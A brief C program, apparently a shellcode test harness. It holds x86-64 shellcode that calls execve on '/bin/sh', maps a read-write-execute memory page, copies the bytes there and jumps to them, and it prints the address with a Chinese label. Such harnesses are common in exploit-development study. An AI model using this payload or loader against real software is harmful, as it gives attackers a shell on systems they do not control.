#include <stdio.h>
#include <string.h>
#include <sys/mman.h>

unsigned char code[] =
    "\x48\x31\xd2\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x73\x68\x00"
    "\x53\x48\x89\xe7\x48\x31\xf6\x48\xc7\xc0\x3b\x00\x00\x00\x0f\x05";

int main(void)
{
    void *mem = mmap(NULL, 4096,
                     PROT_READ | PROT_WRITE | PROT_EXEC,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
printf("shellcode 放在%p\n",mem);
memcpy(mem,code,sizeof(code)-1);
((void(*)(void))mem)();
return 0;
}
